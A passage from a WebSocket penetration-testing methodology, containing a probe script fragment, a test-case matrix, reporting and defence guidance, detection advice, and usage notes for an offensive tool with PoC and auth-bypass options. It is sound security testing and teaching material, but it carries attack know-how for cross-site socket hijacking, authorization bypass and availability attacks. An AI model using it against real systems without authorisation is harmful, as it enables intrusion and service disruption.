    with open(payload_file, encoding="utf-8") as fh:
        payloads = [line.rstrip("\n") for line in fh if line.strip()]

    async with websockets.connect(
        url,
        additional_headers=headers,
        origin=origin,
        max_size=8 * 1024 * 1024,
        ping_interval=None,
    ) as ws:
        print(f"[+] connected; negotiated subprotocol: {ws.subprotocol!r}")
        if auth_message:
            await ws.send(auth_message)
            print(f"[>] auth: {auth_message}")

        async def sender() -> None:
            for payload in payloads:
                await ws.send(payload)
                print(f"[>] {payload}")
                await asyncio.sleep(0.2)

        send_task = asyncio.create_task(sender())
        try:
            while not send_task.done() or ws.state.name == "OPEN":
                try:
                    message = await asyncio.wait_for(ws.recv(), timeout=3.0)
                    print(f"[<] {message}")
                except asyncio.TimeoutError:
                    if send_task.done():
                        break
        finally:
            send_task.cancel()


def main() -> None:
    if len(sys.argv) != 3:
        print(__doc__)
        raise SystemExit(2)
    asyncio.run(probe(sys.argv[1], sys.argv[2]))


if __name__ == "__main__":
    main()
```

Notes on the choices in that script, because each is a deliberate testing decision: `ping_interval=None` disables the library's automatic keepalive pings so the tester controls exactly what is sent (re-enable it for long soak tests); `max_size` raises the client's inbound message cap (default 1 MiB) so an oversized server message is received and recorded instead of killing the probe; `ws.subprotocol` reports what the server actually selected, which catches subprotocol-confusion behaviour; and credentials come from the environment so tokens never land in shell history or the payload file.

A companion pattern worth keeping is the **differential runner**: the same payload file executed under two accounts' cookies, with outputs diffed. Most authorization findings in Phase 3 reduce to "account B's run returned data account A's run should not contain," and a diff states it more convincingly than prose. Build it by invoking the probe twice with different `WS_COOKIE` values and comparing the captured `[<]` lines.

### Browser developer tools and a controlled origin

Two zero-install instruments complete the kit. The browser's own Network panel shows socket connections and their message streams (the **WS** filter; messages under the connection's Messages tab in Chromium-based browsers), which is the quickest way to learn a message grammar before proxying. And the CSWSH proof requires nothing more exotic than a static page on a second origin plus a collector — a local static server on a different port counts as a different origin for development of the proof, but the final demonstration should use a genuinely different registrable domain or a sibling subdomain as the finding dictates, so that `SameSite` and allowlist behaviour match the real attack geometry.

### What is deliberately not listed

Socket fuzzers and niche CLI clients appear and disappear quickly, and several once-popular ones are unmaintained. Rather than name tools that could not be verified as current, this skill relies on the four instruments above — proxy, ZAP, `websocat`, and a scripted `websockets` client — which between them cover interception, replay, raw handshakes, frame-type control, and automation. If an engagement adopts another tool, verify its current documentation before citing its flags in a report, exactly as was done for `websocat` here.

## Test case matrix

A compact execution checklist. "Secure result" is what a correctly built target does; anything else is recorded verbatim as the test outcome. IDs are for the tester's own tracking and report cross-references.

| ID | Test | Secure result |
|---|---|---|
| WS-HS-01 | Handshake with no credential | Refused before upgrade (`401`/`403`), no socket |
| WS-HS-02 | Handshake with expired / revoked credential | Refused before upgrade |
| WS-HS-03 | Handshake with another account's credential | Connects only as that account; no blending of identities |
| WS-HS-04 | Handshake over HTTP/2 extended CONNECT (RFC 8441), repeat of HS-01…03 | Identical outcomes to HTTP/1.1 upgrade path |
| WS-OR-01 | Browser CSWSH proof from a foreign registrable domain | Handshake refused; no channel established |
| WS-OR-02 | Origin matrix rows 1–12 (origin deep-dive) | Every non-allowlisted value refused |
| WS-OR-03 | CSWSH proof from an uncontrolled sibling subdomain | Refused, unless that subdomain is a deliberate, documented trust decision |
| WS-AZ-01 | Privileged message types replayed on an unprivileged connection | Each refused with an error; none executed |
| WS-AZ-02 | Object / room / tenant ID substitution in own messages | Refused or empty result for every foreign identifier |
| WS-AZ-03 | Subscription to another account's channel and to wildcard patterns | Refused; no foreign events received |
| WS-AZ-04 | Action messages sent before the authentication message | Refused; connection closed or operations ignored until authenticated |
| WS-AZ-05 | Second authentication message re-binding the connection to another identity | Refused or connection closed |
| WS-SE-01 | Socket use after logout elsewhere | Connection terminated or reduced to no capability |
| WS-SE-02 | Socket use after password change; fresh handshake with old credential | Live socket terminated; old credential refused |
| WS-SE-03 | Handshake ticket presented twice / after expiry / at a different endpoint | Refused in all three cases |
| WS-IN-01 | Markup payloads in every rendered message field, sent via proxy-edited messages | Stored and broadcast encoded; inert in every consumer tested |
| WS-IN-02 | SQL / NoSQL probe sets in query-shaped message fields | No error-based or behavioural injection signals |
| WS-IN-03 | Type confusion set (array/object/null/oversized number per field) | Schema rejection; no stack traces; connection survives |
| WS-IN-04 | Unknown message types, missing fields, out-of-order operations | Clean per-message errors; no cross-type or cross-user processing |
| WS-TR-01 | Cleartext `ws://` connection attempt to every socket host/port | No listener, or redirect/refusal without a usable channel |
| WS-TR-02 | `wss://` failure fallback behaviour of official clients | No silent downgrade to `ws://` |
| WS-FR-01 | Unmasked client frame; masked server-bound anomalies; reserved opcode; RSV misuse | Connection failed with `1002` in each case |
| WS-FR-02 | Invalid UTF-8 in a text frame | Connection failed with `1007` |
| WS-FR-03 | Non-minimal and MSB-set 64-bit lengths; length larger than data, held open | Clean failure or bounded buffering; no unbounded allocation observed |
| WS-FR-04 | Fragmentation games (tiny fragments, interleaved start, unterminated message) | Correct reassembly or clean failure; no cross-connection confusion |
| WS-CP-01 | `permessage-deflate` offered by a raw client where real clients never offer it | Not negotiated, or negotiated with a decompressed-size cap |
| WS-CP-02 | Compressed message expanding beyond the documented cap (approval-gated) | Connection failed (`1009`) at the cap; service unaffected |
| WS-DS-01 | Concurrent connections per account / per IP up to the agreed ceiling | Documented limit enforced; legitimate handshakes still succeed |
| WS-DS-02 | Idle connections and unanswered-ping connections held | Culled at the documented idle/heartbeat timeout |
| WS-DS-03 | Subscriptions per connection up to the agreed ceiling | Documented limit enforced |
| WS-DS-04 | Single message at and beyond the documented maximum size | Accepted at the limit; failed with `1009` beyond it |
| WS-PX-01 | HTTP-path controls (WAF, IP allowlist, rate limit) replayed against the socket route | Same controls apply to the handshake |
| WS-PX-02 | Credential-minting / socket-config endpoints requested through a shared cache | Responses marked non-cacheable or correctly varied per user |
| WS-GQ-01 | GraphQL operation before `connection_init`; duplicate `connection_init`; reused operation `id` | Refused with `4401` / `4429` / `4409` semantics respectively |
| WS-GQ-02 | HTTP-refused operation issued over the socket | Refused identically over the socket |
| WS-GQ-03 | Legacy GraphQL subprotocol and message names offered | Refused, or accepted only with identical authentication enforcement |

## Evidence & reporting

Socket findings fail in review more often than HTTP findings, because the evidence is transient — the connection closes, the messages scroll away, and the reviewer is left trusting the tester's summary. Counter that deliberately.

**Capture for every finding:**

- The **handshake**: full request and response (method, path, headers, status), exported from the proxy's HTTP history. This is the only HTTP artefact the socket will ever produce, and for handshake findings (CSWSH, origin, credential placement) it is the primary evidence.
- The **message transcript**: the exact messages sent and received, in order, with direction and timestamps, exported from WebSockets history or the probe script's output — not screenshots of a scrolling pane. Redact third-party data, keep test-account data intact.
- The **manipulation artefact**: the CSWSH proof page, the edited Repeater message, or the probe payload file, preserved verbatim so the client can reproduce the finding after the fix.
- The **server-side effect**: the state change observed in the application (email changed, message posted, admin action logged, data returned), captured from the application's own UI or API. Client-side impressions ("the socket replied OK") are supporting evidence, never the finding itself.
- The **preconditions**: cookie `SameSite` posture, browser used, whether the proof origin was cross-site or merely cross-origin (sibling subdomain), and account privileges — the facts that determine real-world exploitability.

**Writing the finding.** Each report entry should state: the endpoint and transport (including subprotocol and negotiated extensions); the class (CSWSH, per-message authorization, injection-over-socket, and so on, with the CWE where one exists — CWE-1385 for missing origin validation, CWE-352 for the CSRF family framing, CWE-409 for decompression bombs, CWE-770 for unbounded resource allocation); the precondition set; the demonstrated read/write set in concrete terms; and the fix at the level of the failed control ("validate `Origin` against an exact allowlist at the upgrade handler for `/chat`, `/notifications`, and `/admin-feed`"), not at the level of the symptom ("the chat is insecure").

**Severity honesty.** CSWSH over a low-value presence feed is not critical because CSWSH over a trading channel would be. Availability observations gathered without active testing are reported as observations with their passive evidence, explicitly marked as not actively demonstrated. Compression-oracle concerns are reported as design observations with preconditions unless bytes were actually recovered. Reviewers trust testers who grade their own evidence; the socket section of a report is where that trust is won or lost.

**Retest protocol.** For each fixed finding, rerun the original artefact unchanged (it should now fail), then run the neighbouring cases: the origin matrix for an origin fix, all message types for an authorization fix, all socket endpoints for a handshake fix. Report retest results per case, including the cases that still fail — a fix that covers `/chat` but not `/admin-feed` is a partial fix, and the report should say exactly that.

## Defence notes

For the client's remediation team; each note maps to a class tested above.

- **Validate `Origin` on every handshake, against an exact allowlist.** Compare the full origin value — scheme, host, port — with no wildcards, substring, or suffix matching, and fail closed (HTTP `403` before upgrading) when the header is missing or unmatched. Apply the check in one shared upgrade path so new endpoints inherit it. This is the primary CSWSH control (OWASP WebSocket Security Cheat Sheet; CWE-1385).
- **Add an unpredictable handshake value as defence in depth.** A CSRF token or, better, a single-use short-lived ticket minted by an authenticated HTTP endpoint and consumed by the handshake defeats CSWSH even if an origin rule is later misconfigured. `SameSite=Lax` or `Strict` session cookies add a third layer; none of the three replaces the others.
- **Keep credentials out of URLs.** Prefer handshake tickets or subprotocol/first-message tokens with short lifetimes. If a URL token is unavoidable, make it single-use or short-lived, exclude query strings from logs, and alert on token reuse from a second network location.
- **Authorize per message and per subscription, not per connection.** Every message handler and every channel join checks the connection's identity against the object, room, tenant, or privilege the message touches — with the same rigour as the equivalent HTTP endpoint. Bind identity server-side at authentication time; never accept a client-supplied user identifier as authoritative.
- **Re-evaluate long-lived connections.** Enforce absolute and idle connection lifetimes, re-check session validity periodically, and terminate sockets on logout, password change, and account disablement. A socket should not outlive the session that created it by more than a deliberate, documented margin.
- **Treat message content as untrusted input — because it is.** Validate every message against a schema (types, lengths, allowed values, allowed message types per role) on the server, encode output for every rendering context the content can reach, and parameterise queries built from message fields. Client-side filtering is a UX feature, never a security boundary.
- **Use `wss://` everywhere; do not listen on `ws://` in production.** For loopback/local-agent sockets, treat the origin check and a per-install token as mandatory, since any web page can attempt the connection.
- **Set explicit resource limits and enforce them at the right layer.** Maximum message size measured on the *decompressed* payload (close `1009` beyond it), maximum connections per account and per IP, maximum subscriptions per connection, idle and incomplete-message timeouts, and ping/pong enforcement that culls dead peers. If `permessage-deflate` is not needed by real clients, do not negotiate it; if it is, cap the inflated size and prefer no-context-takeover parameters for untrusted peers.
- **Make the socket path inherit the HTTP path's controls.** WAF, rate limiting, IP policy, and authentication middleware should cover socket routes explicitly, and the team should be able to answer, for each control, "show me where this applies to `/ws`." Log the handshake with account identity, log security-relevant message actions at the application layer, and alert on handshake failure spikes (ticket guessing and origin probing are visible there if nowhere else).
- **For GraphQL over WebSocket**, validate the `connection_init` credentials before acknowledging, enforce the protocol's refusal close codes (`4401`, `4403`, `4408`), and apply the same operation-level authorization as the HTTP endpoint — parity, verified by test, not assumed from shared code.
- **Verify against ASVS.** OWASP ASVS 5.0 devotes §V4.4 to WebSocket security — transport over TLS, origin verification, dedicated socket tokens where standard session management cannot be used, and obtaining those tokens through the already-authenticated HTTPS session. Mapping each defence above to its ASVS requirement gives the remediation plan an auditable target instead of a list of opinions.

## Deep dive: detection and telemetry — seeing socket abuse at all

Socket traffic is invisible to the controls most organisations actually run:
the handshake is one HTTP log line, and everything after it bypasses HTTP
access logs, most WAF rules, and request-rate dashboards. A detection
programme for sockets therefore has to be built deliberately, and assessing
whether it exists is part of the engagement — a CSWSH or per-message
authorization flaw on an unlogged channel is worse than the same flaw on a
logged one, because exploitation leaves no trace to hunt.

**What to log.** Three event families cover the classes in this skill:

| Event family | Minimum fields | Classes it makes visible |
|---|---|---|
| Handshake outcome | Timestamp, endpoint, account identity (or anonymous), `Origin` value, credential placement used, accept/reject and reject reason, subprotocol and extensions negotiated, source address as seen by the application | CSWSH probing (foreign origins), ticket guessing (reject spikes), origin-matrix scanning, compression negotiation the real client never requests |
| Authorization decision | Connection ID, account, message type, object/room/tenant identifier touched, allow/deny | Per-message and per-subscription authorization failures, identifier substitution, cross-tenant subscription attempts |
| Connection lifecycle | Connection ID, account, open/close timestamps, close code and who initiated it, message count and byte count per direction, subscription count peak | Connection exhaustion, idle-connection hoarding, oversized-message attempts (close `1009`), abnormal-close patterns from framing probes (`1002`, `1007`) |

Two disciplines keep this telemetry safe and useful. First, **log decisions
and identifiers, not message bodies**: bodies carry user content, credentials
in first-message authentication designs, and personal data, and a socket log
that becomes a content archive creates the breach it was meant to detect.
Where a message type is security-relevant, log its type and the object it
touched; sample or hash bodies only under an explicit retention decision.
Second, **give every connection an ID at handshake time and stamp it on every
subsequent event**, including the HTTP request that minted its ticket. Without
that join key, the handshake log and the authorization log cannot be
correlated, and the most valuable detection — an accepted handshake from a
foreign origin followed by privileged message types — cannot be written.

**Detections worth writing**, in the order they usually pay off:

- Handshake accepted with an `Origin` outside the allowlist, or with no
  `Origin` where browser clients are expected — this should be impossible if
  the control works, so any occurrence is either a bypass or a control that
  was never deployed to that endpoint. Alert, do not dashboard.
- Handshake rejection rate per account or source address crossing a
  baseline-derived threshold — ticket guessing and credential stuffing
  against the socket route, which HTTP-focused rate limiting often misses.
- Authorization denials clustered on one connection, especially denials
  naming object IDs in sequence — identifier enumeration over the socket,
  the message-layer analogue of forced browsing.
- Subscriptions to rooms or topics whose names embed another account's or
  tenant's identifier, denied or (worse) allowed.
- Close-code anomalies: repeated `1009` from one source (message-size
  probing), `1002`/`1007` clusters (framing or UTF-8 fuzzing), and
  server-initiated closes immediately after authentication messages
  (first-message credential guessing).
- Connections that outlive their session: socket open at logout, password
  change, or role reduction and still active afterwards. This detection
  requires joining socket lifecycle events against identity events, and it
  converts the long-lived-session gap from an assessment observation into a
  monitored invariant.
- Message-rate or byte-rate per connection far outside the distribution for
  its message type — the observable edge of both abuse and a compromised
  client, and the trigger for the per-connection limits in the defence notes.

**Assessing the telemetry.** Ask for the handshake log of your own test
connections and check that your CSWSH proof, your origin-matrix probes, and
your cross-account replays are visible in it, attributed to the test accounts,
with the foreign origin recorded. If the client's own monitoring cannot see
the assessor's proof, it cannot see an attacker's either, and that sentence —
with the log excerpt, or its absence, as evidence — belongs in the report
next to the underlying flaw.

## Deep dive: backpressure and the slow consumer

WebSocket has no flow control of its own. TCP flow control protects kernel
buffers, but above TCP every layer queues in user-space memory: the browser
queues bytes passed to `send()` that have not yet been transmitted (exposed
to page script as `bufferedAmount`, which counts queued application bytes and
explicitly excludes framing overhead and operating-system buffers), server
libraries queue outbound messages per connection, and pub/sub brokers queue
per subscriber. A consumer that reads slowly — or never — therefore converts
a broadcast feature into a memory-exhaustion vector aimed at the server: one
stalled subscriber on a busy channel accumulates every message the channel
publishes, at the publisher's rate, for as long as the connection stays open.

The testable questions, approval-gated like the other availability classes:

- **Is there a per-connection outbound queue bound?** Subscribe a test
  connection to a channel the tester can publish to (a private test channel,
  never a production broadcast), stop reading from it, publish at a measured
  rate, and observe — via server metrics the client provides, or via the
  connection's eventual fate — whether the server drops messages, closes the
  slow connection, or queues without limit. Stop at the agreed ceiling.
- **What is the drop policy, and is it signalled?** Dropping the oldest
  queued message, dropping the newest, and closing the connection are all
  defensible; silently dropping while the client believes delivery is
  reliable is an integrity flaw in features that carry state (balances,
  orders, collaborative edits), because the client renders a state the server
  never sent in full. Check for sequence numbers or gap signalling the client
  can detect.
- **Does one slow consumer stall the channel for everyone?** In fan-out
  designs that iterate subscribers synchronously, a single blocked write can
  delay delivery to every other subscriber — head-of-line blocking at the
  application layer. Measure delivery latency to a healthy test subscriber
  with and without a stalled one, at small scale, under the same approval.
- **Client-side queue discipline.** The mirror flaw in the legitimate client:
  page script that calls `send()` in a loop without watching `bufferedAmount`
  can queue unboundedly in the browser when the network stalls. This is a
  robustness note for the client's own code, and the fix pattern below is
  the reference implementation to recommend.

```js
// Backpressure-aware sender: bounded queue, explicit overflow policy.
// Works against the browser WebSocket API; `socket.bufferedAmount` is the
// bytes queued by send() but not yet transmitted to the network.
function createBoundedSender(socket, { maxQueuedBytes = 1 << 20,
                                       highWaterBytes = 1 << 18 } = {}) {
  const queue = [];
  let queuedBytes = 0;
  let timer = null;

  function pump() {
    timer = null;
    while (queue.length > 0 && socket.bufferedAmount < highWaterBytes) {
      const next = queue.shift();
      queuedBytes -= next.bytes;
      socket.send(next.data);
    }
    if (queue.length > 0 && socket.readyState === WebSocket.OPEN) {
      timer = setTimeout(pump, 25);
    }
  }

  return {
    // Returns false when the message was refused by policy, so the caller
    // decides whether to drop, coalesce, or surface an error — silently
    // queueing forever is the failure mode being prevented.
    send(data) {
      const bytes = typeof data === 'string'
        ? new TextEncoder().encode(data).length
        : data.byteLength;
      if (socket.readyState !== WebSocket.OPEN) return false;
      if (queuedBytes + socket.bufferedAmount + bytes > maxQueuedBytes) {
        return false;
      }
      queue.push({ data, bytes });
      queuedBytes += bytes;
      if (timer === null) pump();
      return true;
    },
    get pendingBytes() { return queuedBytes + socket.bufferedAmount; },
  };
}
```

Note what `bufferedAmount` cannot tell the sender: it reaches zero when bytes
have been handed to the operating system, not when the peer has received or
processed them. Delivery assurance still needs application-level
acknowledgements; backpressure only bounds memory. Reports should keep the
two properties separate, because a fix that bounds the queue does not make
delivery reliable, and a design that acknowledges every message can still
exhaust memory if its queues are unbounded.

## Deep dive: reconnection, resume, and replay

Real-time clients reconnect — after network drops, deploys, and load-balancer
recycling — and the reconnection path is a second authentication and
authorization surface that is tested far less than the first connection.

| Mechanism | What to test | Failure shape |
|---|---|---|
| Automatic reconnect with the same credential | Does the reconnect re-run the full handshake checks (origin, ticket freshness, account state), or resume on trust? | A revoked or expired credential that cannot open a *new* socket can still *resume* an old one indefinitely |
| Resume / session tokens | Is the resume token bound to the account, single-use or rotating, and short-lived? Present account A's resume token on account B's connection | Cross-account resume: B's socket inherits A's subscriptions and identity |
| Last-seen sequence / replay buffers | Request replay from an old sequence number, from another account's stream position, or with a fabricated position | Replay delivers events addressed to another account, or history the account joined too late to see |
| Missed-message catch-up | Disconnect, generate events in a private test channel, reconnect, compare what is delivered | Catch-up that over-delivers (other tenants' events) or silently under-delivers state the client then renders as current |
| Duplicate delivery on reconnect | Send an action, drop the connection before the acknowledgement, reconnect and let the client retry | The action executes twice: no idempotency key, or the key is scoped per connection instead of per account |
| Reconnect storms | Many clients reconnecting simultaneously after a deploy or outage — assess by design review and agreed small-scale test only | No jitter/backoff in the client, no handshake rate limit per account, ticket-minting endpoint saturated by the reconnect wave it exists to serve |
| Subscription restoration | Client re-subscribes automatically on reconnect; server restores prior subscriptions automatically | Restored subscriptions skip the per-subscription authorization check that a fresh subscribe would face — including subscriptions the account has since lost access to |

The duplicate-delivery row deserves emphasis because it is where socket
design meets money: any message that moves value, sends a communication, or
mutates state needs an idempotency key generated by the client per *action*,
remembered by the server per *account*, for longer than the client's retry
window. Test it directly: perform the action on a test account, kill the
connection at the moment of sending, reconnect, replay the identical message
bytes, and count executions server-side. Two executions is the finding;
exactly one, with the replay acknowledged as a duplicate, is the control
working.

## Deep dive: binary messages and opcode confusion

Text frames carry a UTF-8 validity requirement (invalid UTF-8 in a text
message is a protocol failure, close `1007`); binary frames carry no such
requirement, which makes the text/binary distinction itself a test surface.
Applications that accept both opcodes on one endpoint frequently route them
to different handlers with different validation, or — worse — route both to
the same handler after a lossy conversion.

- **Opcode substitution.** Send the legitimate JSON message as a binary frame
  instead of a text frame, and vice versa. Positive: one opcode path skips
  schema validation, authorization, or logging that the other enforces.
- **Encoding smuggling in binary.** Place text-protocol content (JSON, or a
  delimiter-bearing string) inside a binary frame where a downstream consumer
  decodes it as text without the checks the text path applies. The reverse —
  binary content in a text frame with invalid UTF-8 — tests whether the
  server fails the connection (`1007`, conformant), replaces bytes silently,
  or passes them to a handler that interprets them differently.
- **Browser-side type handling.** Page script receives binary messages as
  `Blob` or `ArrayBuffer` depending on `binaryType`. A client that assumes
  text and calls string methods on binary data, or that renders decoded
  binary content as HTML, converts a server-side binary channel into a
  client-side injection sink. Check what the legitimate client does with an
  unexpected binary message on a text channel, using test accounts only.
- **Structured binary formats.** Where messages are protobuf, MessagePack, or
  a hand-rolled TLV format, the injection battery changes shape: unknown
  field numbers, oversized length prefixes, deeply nested embedded messages,
  and duplicate singular fields (where parsers differ on first-wins versus
  last-wins, exactly as in parameter pollution). The authorization questions
  do not change — a binary message naming another account's object is the
  same finding as a JSON one, and the evidence transcript must include the
  decoded form alongside the raw bytes so a reviewer can read it.

## Common mistakes

- **Claiming CSWSH from a raw client.** `websocat` or `curl`-style handshakes can set any `Origin`; acceptance there proves nothing. CSWSH is proven from a browser, cross-origin, with the victim's cookies doing the work — or not at all.
- **Reporting "no `Origin` check" without the preconditions.** If the handshake does not rely on ambient credentials (no cookies; a token a cross-site page cannot know), missing origin validation may be a hardening note, not a hijacking vulnerability. State the credential model first.
- **Ignoring `SameSite` in the write-up.** Asserting universal exploitability while the session cookie is `SameSite=Strict` — or dismissing a finding because "browsers default to Lax" when the cookie is `SameSite=None` or the attacker page can live on a sibling subdomain — both mislead the client. Record the observed posture and the tested geometry.
- **Testing only the happy-path endpoint.** Applications grow second and third sockets (notifications, admin feeds, support chat) that miss controls applied to the first. The endpoint inventory from Phase 1 is part of the finding surface; an untested socket endpoint is an untested claim.
- **Treating the socket as out of scope for injection testing.** Running a full XSS/SQLi battery over HTTP forms while sending nothing worse than a long string over the socket misses the class PortSwigger's labs are built on. Message fields are parameters.
- **Forgetting the server-to-client direction.** Profile fields and other stored values rendered when they arrive *inside* server messages are XSS sinks testers walk past because "the payload went in over HTTP."
- **Describing masking as encryption.** It is a proxy-cache-poisoning countermeasure with the key in the frame. Reports that credit masking with confidentiality — or fault `wss://` stacks for "relying on masking" — lose credibility with any reviewer who has read RFC 6455 §10.3.
- **Detonating availability tests to prove a limit is missing.** The decompression bomb and the connection flood are the two tests in this skill that can take the target down for real users. Ceiling first, approval in writing, smallest proof — or report the observation passively.
- **Confusing the two GraphQL socket protocols.** Sending legacy `start` messages to a `graphql-transport-ws` server (or `subscribe` to a legacy one) produces silence that looks like authorization. Identify the negotiated subprotocol before drawing conclusions from non-responses.
- **Letting evidence evaporate.** Closing the proxy project before exporting handshakes and transcripts, or reporting from screenshots of a message pane, leaves findings unreproducible. Export first, analyse second.
- **Assuming a framework did it for you — in either direction.** Some frameworks check `Origin` by default in some configurations (and famously ship helpers whose default or tutorial-overridden `CheckOrigin` behaviour disables it). Test the deployed behaviour; do not report the framework's documentation as the target's posture, whether the claim is "vulnerable" or "safe."

## Self-check

Before submitting a WebSocket assessment, the tester should be able to answer yes to each of the following — or name the item as an explicit gap in the report:

- [ ] Every socket endpoint discovered in traffic and source is inventoried, with its subprotocol, extensions, and credential placement recorded.
- [ ] For each endpoint, the handshake was tested with the credential stripped, substituted, expired, and replayed — and rejection behaviour (before vs after upgrade) noted.
- [ ] CSWSH was tested **from a browser**, from a genuinely different origin, with a test victim account — and the `SameSite` posture and tested origin geometry are written into the finding or the negative result.
- [ ] The full origin bypass matrix (absent, `null`, prefix, suffix, sibling subdomain, scheme, port) was run per endpoint, not once per application.
- [ ] Handshake header trust (`X-Forwarded-For` and equivalents) was probed where any IP-based decision was observed.
- [ ] Two accounts of differing privilege were used for per-message and per-subscription authorization replay, including identifier substitution and out-of-order/pre-auth message tests.
- [ ] Every client-supplied message field received the injection battery appropriate to its sink, including bypassing any client-side filter via the proxy, and server-to-client rendering sinks were considered.
- [ ] Session lifetime was measured: post-logout, post-password-change, and post-revocation behaviour of both live sockets and fresh handshakes.
- [ ] Transport was verified: no production `ws://` listener, no downgrade fallback, loopback listeners (if any) origin-checked.
- [ ] Framing probes (masking, reserved opcodes, invalid UTF-8, length and fragmentation games) were run against a raw client, and every non-`1002`/`1007` outcome is recorded with the exact frame sequence that produced it.
- [ ] Where `permessage-deflate` is negotiated, its parameters and the decompressed-size cap were established — actively only within the agreed ceiling.
- [ ] Availability limits (connections, subscriptions, message size, idle timeouts) are reported as measured numbers with their test conditions, or explicitly as passive observations where approval for active testing was not granted.
- [ ] Where GraphQL runs over the socket, the wire protocol was identified, `connection_init` validation timing and refusal codes were probed, and HTTP-refused operations were retried over the socket — with GraphQL-layer depth testing left to, and cross-referenced with, the GraphQL methodology.
- [ ] Proxy/CDN divergence was checked: socket routes inherit the HTTP controls, credential-minting endpoints are not shared-cacheable, and handshake logging exists.
- [ ] Every finding ships with the handshake capture, the message transcript, the manipulation artefact, and a server-side effect — and every fix was retested with the neighbouring cases, not only the reported one.

## Sources & references

- RFC 6455 — *The WebSocket Protocol* (IETF, December 2011): handshake (§4), framing and masking (§5), close codes (§7.4), security considerations including the proxy cache-poisoning rationale for masking (§10). https://www.rfc-editor.org/rfc/rfc6455
- RFC 7692 — *Compression Extensions for WebSocket* (IETF, December 2015): `permessage-deflate`, negotiation parameters, context takeover. https://www.rfc-editor.org/rfc/rfc7692
- RFC 8441 — *Bootstrapping WebSockets with HTTP/2* (IETF, September 2018): extended CONNECT and the `:protocol` pseudo-header. https://www.rfc-editor.org/rfc/rfc8441
- OWASP Application Security Verification Standard (ASVS) 5.0 — §V4.4 (WebSocket security): `wss://` transport, origin verification, dedicated WebSocket tokens, and token issuance over the authenticated HTTPS session.
- OWASP — *WebSocket Security Cheat Sheet*: origin validation, CSWSH defences, `wss://` requirement, session handling for long-running connections, input validation of messages. https://cheatsheetseries.owasp.org/cheatsheets/WebSocket_Security_Cheat_Sheet.html
- OWASP Web Security Testing Guide — *WSTG-CLNT-09, Testing WebSockets*: origin testing method, including why browser-based testing is required for a valid CSWSH result. https://owasp.org/www-project-web-security-testing-guide/
- CWE-1385 — *Missing Origin Validation in WebSockets* (MITRE): the weakness catalogue entry for the CSWSH root cause. https://cwe.mitre.org/data/definitions/1385.html
- PortSwigger Web Security Academy — *WebSockets*: manipulating messages and handshakes in Burp Suite, XSS via a client-filtered chat message, cross-site WebSocket hijacking, and handshake header manipulation. https://portswigger.net/web-security/websockets
- PortSwigger — *Burp Suite documentation, WebSocket features*: WebSockets history, interception rules, Repeater connection handling (attach, clone, reconnect, handshake editing). https://portswigger.net/burp/documentation
- Christian Schneider (2013) — the original public description of Cross-Site WebSocket Hijacking and the case for mandatory origin checking on cookie-authenticated handshakes.
- CVE-2023-0957 — Gitpod: insufficient origin validation on WebSocket connections permitting account takeover (reported by Snyk Security Labs). CVE-2024-26135 — MeshCentral CSWSH (fixed in 1.1.21). CVE-2021-1403 — Cisco IOS XE web UI CSWSH. Cited as evidence the class recurs in maintained products; consult the NVD entries for authoritative affected-version data.
- `graphql-ws` project — *GraphQL over WebSocket Protocol* (`graphql-transport-ws`): message types, lifecycle, and the 44xx application close codes (`4401`, `4403`, `4408`, `4409`, `4429`). The legacy `subscriptions-transport-ws` protocol is documented by its own (deprecated) project specification.
- WHATWG — *WebSockets Standard*: the browser API surface, including the absence of custom handshake header control that drives token-placement patterns. https://websockets.spec.whatwg.org/
- websocat — project documentation and `--help` / `--help=long` output (v1.14.x): flags cited in the Tooling section (`-t`, `-b`, `-1`, `-n`, `-k`, `-H`, `--origin`, `-s`, specifiers) verified against the tool's own help text. https://github.com/vi/websocat
- Python `websockets` library — documentation: asyncio client (`websockets.asyncio.client.connect`), `additional_headers`, `origin`, `max_size`, and subprotocol negotiation. https://websockets.readthedocs.io/

*Part of Muse-Red by adip (adiprmx) — the original library at github.com/adiprmx/Muse-Red. © 2026 adip, licensed under the Muse-Red License (MRL) v1.0.*

<!-- usage:start -->


## Paket skrip — cara pakai

offensive-websocket-security - handshake, CSWSH and frame crafts.

**Prasyarat:** Python 3.9+ dan repo ini sudah di-clone. Tidak ada dependensi
eksternal; semua modul memakai stdlib. Skrip berjalan sama di Android (Termux atau
Harness), Linux, macOS dan Windows — shell dan path dipilih otomatis lewat
`mred.sysinfo`.

Berkas alat: `scripts/offensive_websocket.py`

### Langkah 1 — cek alatnya ada

```bash
python3 tools/muse-run.py websocket --help
```

Sinopsis: `usage: offensive_websocket [-h] --url URL [--origin ORIGIN] [--cookie COOKIE] [--send SEND] [--poc POC] [--auth-bypass] [--timeout TIMEOUT] [--evidence EVIDENCE]`

### Langkah 2 — jalankan dari root repo

```bash
python3 tools/muse-run.py websocket --url 'https://target.tld'
```

Tambahkan `--evidence ./evidence` untuk menyimpan bukti JSONL/TSV berstempel
waktu. Semua temuan yang mau masuk laporan harus lewat folder ini.

```bash
python3 tools/muse-run.py websocket --evidence ./evidence
```

### Langkah 3 — baca hasilnya

- exit code `0` = alat selesai, bukan berarti target rentan
- exit code `1` = gagal jalan (argumen salah, target tidak merespons, atau nol temuan)
- output manusia ada di stdout, bukti mesin ada di `evidence/`

### Opsi

| Opsi | Arti |
|---|---|
| `--help` | show this help message and exit |
| `--url URL` | — |
| `--origin ORIGIN` | — |
| `--cookie COOKIE` | — |
| `--send SEND` | — |
| `--poc POC` | — |
| `--auth-bypass` | — |
| `--timeout TIMEOUT` | — |
| `--evidence EVIDENCE` | — |

### Kalau gagal

| Gejala | Penyebab | Tindakan |
|---|---|---|
| `tidak ada script` | nama salah | `python3 tools/muse-run.py --list` |
| timeout | target lambat / filter | naikkan `--timeout`, pakai proxy |
| `ModuleNotFoundError: mred` | dijalankan bukan dari root | `cd` ke root repo |
| nol temuan | bisa jadi target aman | cek manual sebelum menyimpulkan |
<!-- usage:end -->
